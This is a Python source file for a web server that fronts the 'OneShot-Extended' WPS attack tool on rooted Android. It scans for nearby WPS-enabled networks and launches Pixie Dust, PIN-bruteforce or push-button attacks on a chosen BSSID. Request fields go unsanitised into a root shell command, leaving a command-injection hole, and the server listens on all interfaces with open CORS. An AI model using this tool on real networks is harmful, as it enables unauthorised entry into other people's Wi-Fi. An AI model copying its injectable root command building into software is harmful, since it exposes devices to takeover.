#!/data/data/com.termux/files/usr/bin/python3
# OneShot-Extended WebUI Server for Magisk (v11 - Current networks only)
import http.server
import socketserver
import subprocess
import json
import os
import signal
import sys
import re
import threading
import time

PORT = 8080
ONESHOT_DIR = "/data/adb/oneshot-extended"
WEBROOT = "/data/adb/modules/oneshot-extended/webroot"
running_processes = {}

class OneShotHandler(http.server.BaseHTTPRequestHandler):
    
    def do_GET(self):
        if self.path == '/' or self.path == '/index.html':
            self.serve_file(f'{WEBROOT}/index.html')
        elif self.path == '/api/status':
            self.send_json(self.get_status())
        elif self.path == '/api/networks':
            self.send_json(self.scan_networks())
        elif self.path == '/api/modules':
            self.send_json(self.check_modules())
        else:
            self.send_error(404)
    
    def do_POST(self):
        content_length = int(self.headers.get('Content-Length', 0))
        post_data = self.rfile.read(content_length)
        
        if self.path == '/api/attack':
            data = json.loads(post_data.decode())
            self.send_json(self.start_attack(data))
        elif self.path == '/api/stop':
            self.send_json(self.stop_attack())
        elif self.path == '/api/scan':
            self.send_json(self.scan_networks())
        elif self.path == '/api/start-server':
            self.send_json(self.start_server_endpoint())
        elif self.path == '/api/stop-server':
            self.send_json(self.stop_server_endpoint())
        else:
            self.send_error(404)
    
    def do_OPTIONS(self):
        self.send_response(200)
        self.send_header('Access-Control-Allow-Origin', '*')
        self.send_header('Access-Control-Allow-Methods', 'GET, POST, OPTIONS')
        self.send_header('Access-Control-Allow-Headers', 'Content-Type')
        self.end_headers()
    
    def send_json(self, data):
        self.send_response(200)
        self.send_header('Content-type', 'application/json')
        self.send_header('Access-Control-Allow-Origin', '*')
        self.end_headers()
        self.wfile.write(json.dumps(data).encode())
    
    def serve_file(self, filepath):
        try:
            with open(filepath, 'rb') as f:
                content = f.read()
            self.send_response(200)
            self.send_header('Content-type', 'text/html; charset=utf-8')
            self.send_header('Access-Control-Allow-Origin', '*')
            self.send_header('Content-Length', len(content))
            self.end_headers()
            self.wfile.write(content)
        except FileNotFoundError:
            self.send_error(404, f'File not found: {filepath}')
        except Exception as e:
            self.send_error(500, str(e))
    
    def get_status(self):
        try:
            result = subprocess.run(['su', '-c', f'ls {ONESHOT_DIR}'], capture_output=True, text=True, timeout=5)
            return {'success': result.returncode == 0, 'installed': result.returncode == 0, 'message': 'Module installed'}
        except Exception as e:
            return {'success': False, 'message': str(e)}
    
    def check_modules(self):
        try:
            result = subprocess.run(['su', '-c', 'ls -la /data/adb/modules/oneshot-extended/'], capture_output=True, text=True, timeout=5)
            return {'success': result.returncode == 0, 'output': result.stdout if result.returncode == 0 else result.stderr}
        except Exception as e:
            return {'success': False, 'message': str(e)}
    
    def scan_networks(self):
        """Scan using Android cmd wifi - shows ONLY CURRENT networks (Age < 10 sec)"""
        try:
            # Trigger a fresh scan
            subprocess.run(['su', '-c', 'cmd wifi start-scan'], capture_output=True, timeout=10)
            time.sleep(5)  # Wait for scan to complete
            
            # Get scan results with Age column
            result = subprocess.run(['su', '-c', 'cmd wifi list-scan-results'], capture_output=True, text=True, timeout=10)
            
            networks = []
            seen_bssids = set()
            
            if result.returncode == 0 and result.stdout:
                lines = result.stdout.strip().split('\n')
                
                # Skip header line
                for line in lines[1:]:
                    if not line.strip():
                        continue
                    
                    # Parse: BSSID  Freq  RSSI  Age  SSID  Flags
                    parts = line.split()
                    if len(parts) < 6:
                        continue
                    
                    bssid = parts[0].upper()
                    freq = parts[1]
                    rssi = parts[2]
                    age = parts[3]
                    
                    # Skip old networks (Age > 10 seconds)
                    try:
                        if float(age) > 10:
                            continue
                    except:
                        pass
                    
                    # Find SSID (may have spaces, so look for flags starting with [)
                    ssid = 'Hidden'
                    flags = ''
                    for i, part in enumerate(parts[4:], 4):
                        if part.startswith('['):
                            ssid = ' '.join(parts[4:i]) if i > 4 else 'Hidden'
                            flags = ' '.join(parts[i:])
                            break
                    
                    if not ssid or ssid == '':
                        ssid = 'Hidden'
                    
                    # Skip if no WPS support or already seen
                    if 'WPS' not in flags:
                        continue
                    
                    if bssid in seen_bssids or bssid == '00:00:00:00:00:00':
                        continue
                    
                    seen_bssids.add(bssid)
                    
                    # Convert frequency to channel
                    channel = '?'
                    if freq.isdigit():
                        f = int(freq)
                        if 2412 <= f <= 2484:
                            channel = str((f - 2412) // 5 + 1)
                        elif 5000 <= f <= 5900:
                            channel = str((f - 5000) // 5)
                    
                    # Check if WPS is locked
                    wps_locked = 'Yes' if 'WPS' in flags else 'No'
                    
                    networks.append({
                        'bssid': bssid,
                        'essid': ssid,
                        'channel': channel,
                        'rssi': rssi,
                        'wps_locked': wps_locked,
                        'wps_version': '?'
                    })
            
            # Sort by signal strength (strongest first)
            networks.sort(key=lambda x: int(x['rssi']) if str(x['rssi']).lstrip('-').isdigit() else -100, reverse=True)
            
            return {
                'success': True,
                'networks': networks[:30],
                'message': f'Found {len(networks)} CURRENT WPS networks'
            }
        except Exception as e:
            return {'success': False, 'message': str(e), 'networks': []}
    
    def get_pin_from_csv(self, bssid):
        """Look up PIN for BSSID in pins.csv"""
        try:
            pins_file = f'{ONESHOT_DIR}/pins.csv'
            if not os.path.exists(pins_file):
                return None
            
            bssid_clean = bssid.lower().replace(':', '').replace('-', '')
            
            with open(pins_file, 'r') as f:
                for line in f:
                    line = line.strip()
                    if not line or line.startswith('#'):
                        continue
                    
                    # Format: BSSID,PIN or BSSID:PIN
                    if ',' in line:
                        parts = line.split(',')
                        if len(parts) >= 2:
                            csv_bssid = parts[0].lower().replace(':', '').replace('-', '')
                            pin = parts[1].strip()
                        else:
                            continue
                    elif ':' in line:
                        parts = line.split(':')
                        csv_bssid = parts[0].lower().replace(':', '').replace('-', '')
                        pin = parts[1].strip() if len(parts) > 1 else ''
                    else:
                        continue
                    
                    if csv_bssid == bssid_clean:
                        return pin
        except Exception as e:
            print(f"PIN lookup error: {e}")
        return None
    
    def start_attack(self, data):
        attack_type = data.get('type', 'pixie')
        interface = data.get('interface', 'wlan0')
        bssid = data.get('bssid', '')
        pin = data.get('pin', '')
        
        if not bssid:
            return {'success': False, 'message': 'No BSSID provided'}
        
        # Auto-select PIN from CSV if not provided
        if not pin and attack_type == 'bruteforce':
            csv_pin = self.get_pin_from_csv(bssid)
            if csv_pin:
                pin = csv_pin
                print(f"Auto-selected PIN from CSV for {bssid}: {pin}")
        
        cmd = f'{ONESHOT_DIR}/run-root.sh -i {interface} -b {bssid}'
        
        if attack_type == 'pixie':
            cmd += ' -K'
        elif attack_type == 'bruteforce':
            cmd += ' --bruteforce'
            if pin:
                cmd += f' -p {pin}'
        elif attack_type == 'pbc':
            cmd += ' --pbc'
        
        try:
            process = subprocess.Popen(['su', '-c', cmd], stdout=subprocess.PIPE, stderr=subprocess.PIPE, preexec_fn=os.setsid)
            running_processes['attack'] = process
            
            try:
                stdout, stderr = process.communicate(timeout=300)
                return {
                    'success': process.returncode == 0,
                    'output': stdout.decode() if stdout else '',
                    'error': stderr.decode() if stderr else '',
                    'returncode': process.returncode
                }
            except subprocess.TimeoutExpired:
                return {'success': False, 'message': 'Attack timed out (5 min limit)'}
        except Exception as e:
            return {'success': False, 'message': str(e)}
    
    def stop_attack(self):
        if 'attack' in running_processes:
            try:
                os.killpg(os.getpgid(running_processes['attack'].pid), signal.SIGTERM)
                running_processes.pop('attack')
                return {'success': True, 'message': 'Attack stopped'}
            except Exception as e:
                return {'success': False, 'message': str(e)}
        return {'success': False, 'message': 'No attack running'}
    
    def start_server_endpoint(self):
        """Start a NEW server process using root"""
        try:
            subprocess.Popen(
                ['su', '-c', 'nohup /data/data/com.termux/files/usr/bin/python3 /data/adb/oneshot-extended/webui-server.py > /data/local/tmp/server.log 2>&1 &'],
                stdout=subprocess.DEVNULL,
                stderr=subprocess.DEVNULL,
                start_new_session=True
            )
            return {'success': True, 'message': 'Server starting in background...'}
        except Exception as e:
            return {'success': False, 'message': str(e)}
    
    def stop_server_endpoint(self):
        """Kill ALL webui-server.py processes using pkill"""
        try:
            subprocess.run(['su', '-c', 'pkill -9 -f webui-server'], capture_output=True, timeout=5)
            threading.Thread(target=self.shutdown_self).start()
            return {'success': True, 'message': 'Server stopping...'}
        except Exception as e:
            return {'success': False, 'message': str(e)}
    
    def shutdown_self(self):
        """Shutdown this server process"""
        time.sleep(1)
        os._exit(0)
    
    def log_message(self, format, *args):
        pass

def run_server():
    os.chdir(ONESHOT_DIR)
    socketserver.TCPServer.allow_reuse_address = True
    
    with socketserver.TCPServer(("", PORT), OneShotHandler) as httpd:
        print(f"OneShot-Extended WebUI Server running at http://localhost:{PORT}")
        print(f"Open http://127.0.0.1:{PORT} in your browser")
        print("Press Ctrl+C to stop")
        sys.stdout.flush()
        
        try:
            httpd.serve_forever()
        except KeyboardInterrupt:
            print("\nShutting down server...")
            if 'attack' in running_processes:
                os.killpg(os.getpgid(running_processes['attack'].pid), signal.SIGTERM)
            httpd.shutdown()

if __name__ == "__main__":
    run_server()
